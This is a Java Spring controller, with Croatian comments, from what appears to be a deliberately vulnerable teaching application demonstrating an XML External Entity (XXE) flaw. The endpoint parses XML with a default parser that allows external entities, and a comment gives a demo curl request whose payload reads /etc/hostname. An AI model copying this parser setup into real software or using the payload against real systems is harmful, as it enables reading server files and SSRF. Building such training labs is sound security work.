package hr.span.misconfig.web;

import org.springframework.http.MediaType;
import org.springframework.web.bind.annotation.PostMapping;
import org.springframework.web.bind.annotation.RequestBody;
import org.springframework.web.bind.annotation.ResponseBody;
import org.springframework.web.bind.annotation.RestController;

import javax.xml.parsers.DocumentBuilder;
import javax.xml.parsers.DocumentBuilderFactory;
import java.io.ByteArrayInputStream;
import java.nio.charset.StandardCharsets;
import org.w3c.dom.Document;

/**
 * A02 MISCONFIGURATION #8 - XXE (XML External Entity, CWE-611).
 *
 * XML parser je ostavljen u zadanoj konfiguraciji koja DOPUSTA vanjske entitete (DOCTYPE).
 * Napadac moze procitati lokalne datoteke ili izvesti SSRF kroz XML.
 *
 * Demo napad (procitaj /etc/hostname ili neku lokalnu datoteku):
 *   curl -X POST http://localhost:8080/xml/parse \
 *     -H "Content-Type: application/xml" \
 *     --data '<?xml version="1.0"?>
 *             <!DOCTYPE foo [ <!ENTITY xxe SYSTEM "file:///etc/hostname"> ]>
 *             <narudzba><artikl>&xxe;</artikl></narudzba>'
 *
 * Odgovor ce sadrzavati sadrzaj datoteke umjesto naziva artikla.
 */
@RestController
public class XmlController {

    @PostMapping(value = "/xml/parse", consumes = MediaType.APPLICATION_XML_VALUE)
    @ResponseBody
    public String parse(@RequestBody String xml) {
        try {
            // RANJIVO: tvornica parsera u zadanim postavkama dopusta DOCTYPE i vanjske entitete.
            DocumentBuilderFactory dbf = DocumentBuilderFactory.newInstance();
            DocumentBuilder builder = dbf.newDocumentBuilder();
            Document doc = builder.parse(new ByteArrayInputStream(xml.getBytes(StandardCharsets.UTF_8)));
            String content = doc.getDocumentElement().getTextContent();
            return "Obradena narudzba, artikl: " + content;
        } catch (Exception e) {
            return "Greska kod parsiranja: " + e.getMessage();
        }
    }
}
